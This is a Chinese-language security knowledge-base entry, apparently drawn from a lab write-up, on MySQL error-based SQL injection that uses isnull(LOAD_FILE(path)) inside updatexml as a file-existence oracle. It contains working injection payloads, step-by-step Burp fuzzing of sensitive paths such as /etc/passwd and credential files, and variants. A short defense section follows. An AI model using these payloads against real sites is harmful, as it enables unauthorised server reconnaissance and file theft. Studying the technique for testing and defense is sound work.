---
id: web-generic-sqli-isnull-load-file-file-existence-oracle
title: load_file 文件存在性探测：报错注入回显 isnull(LOAD_FILE(path)) 的 0/1，配合 Burp 批量 fuzz 敏感文件路径
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-isnull-load-file-existence-oracle
tags:
- sqli
- mysql
- load-file
- error-based
- file-existence
- oracle
- fuzz
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:19:21+08:00'
  notes: 已对照原文核对：updatexml(0,concat(0x7e,isnull(LOAD_FILE(path)),0x7e),0) 回显 ~0~/~1~ 判断文件存在性、配合 burp fuzz 表述均与原文一致；原文未标版本，无 CVE。
url: /docs/web/generic/sqli/web-generic-sqli-isnull-load-file-file-existence-oracle/
draft: false
kb_aliases:
- isnull load_file 文件存在
- load_file 存在性盲注
- isnull(LOAD_FILE())
- SQL注入 文件扫描
- 报错注入 探测文件
---

## 一句话结论

SQL 注入（尤其只回显报错的注入）可用 `updatexml(0,concat(0x7e,isnull(LOAD_FILE('/path')),0x7e),0)` 把 0/1 带进错误信息：回显 `~0~` 表示文件存在且可读，`~1~` 表示不存在/不可读；配合 Burp Intruder 替换路径即可批量 fuzz 服务器敏感文件是否存在（配置文件、源码、凭据等）。

## 原理

- `LOAD_FILE(path)` 读取文件内容；当当前 DB 用户无 FILE 权限、路径不存在、受 secure_file_priv 限制或文件不可读时返回 NULL。
- `isnull(x)` 在 x 为 NULL 时返回 1，否则返回 0。
- 把 0/1 拼进值得报错的表达式：`updatexml(0,concat(0x7e,isnull(LOAD_FILE(path)),0x7e),0)` → `ERROR 1105 (HY000): XPATH syntax error: '~0~'`（文件可读、存在）或 `'~1~'`（不存在/不可读）。
- 原文示例：`/var/lib/mysql-files/4.php` → '~0~'（存在）；`/var/lib/mysql-files/1.php` → '~1~'（不存在）。
- 相比直接 load_file 读内容（受回显长度/位置限制），isnull 只带出 1 bit，天然适合报错注入或盲注场景；配合 Burp 字典可枚举服务器文件是否存在。

## 触发条件

- SQL 注入可执行子查询并回显数据库错误（updatexml/extractvalue 等）或可做盲注。
- 当前 DB 用户有 FILE 权限（否则 LOAD_FILE 恒 NULL，全部回 1，不可区分）。
- secure_file_priv 为空或包含目标路径（限制目录时需在允许目录内）。
- 知道或可猜路径字典。

## 利用步骤

1. 确认报错注入可用：`and updatexml(1,concat(0x7e,version(),0x7e),1)`。
2. 确认 FILE 权限与 secure_file_priv（`select @@secure_file_priv` 或报错带出）。
3. 用已知存在文件验证 oracle：`and updatexml(0,concat(0x7e,isnull(LOAD_FILE('/etc/passwd')),0x7e),0)` → '~0~'。
4. Burp Intruder：把 path 设为 payload 位置，载入敏感路径字典（/etc/passwd、web 根配置、备份、源码路径等），按响应是否含 `~0~` 筛出存在的文件。
5. 对存在的文件再用 union/报错/时间盲注读 load_file 内容，或继续探测。

## PoC

```sql
-- 存在且可读 → 0
select * from flag where flag='' and updatexml(0,concat(0x7e,isnull(LOAD_FILE('/var/lib/mysql-files/4.php')),0x7e),0);
-- ERROR 1105 (HY000): XPATH syntax error: '~0~'

-- 不存在 → 1
select * from flag where flag='' and updatexml(0,concat(0x7e,isnull(LOAD_FILE('/var/lib/mysql-files/1.php')),0x7e),0);
-- ERROR 1105 (HY000): XPATH syntax error: '~1~'
```

## 变体与关联

- load_file 读内容（union/报错/时间盲注）与写文件见 [[web-generic-sqli-mysql-outfile-general-log-webshell]]、[[web-generic-sqli-mysql-outfile-filename-clause-injection]]。
- 变体：`if(isnull(load_file(path)), 1, sleep(2))` 做时间盲注 oracle；`length(load_file(path))` 粗略测文件大小；换 extractvalue/double 溢出等报错函数回显 0/1。
- 边界：无 FILE 权限或 secure_file_priv 受限时全为 NULL（全 1）；目录路径 LOAD_FILE 也返回 NULL；NULL 同时覆盖「不存在」与「无权限读」，只能判可读性。

## 检测与防御

- 参数化查询；数据库账号最小权限（不授 FILE）；secure_file_priv 设为 NULL。
- 检测：payload 含 `isnull(LOAD_FILE(` / `load_file(` 的报错注入与大量路径 fuzz 请求。
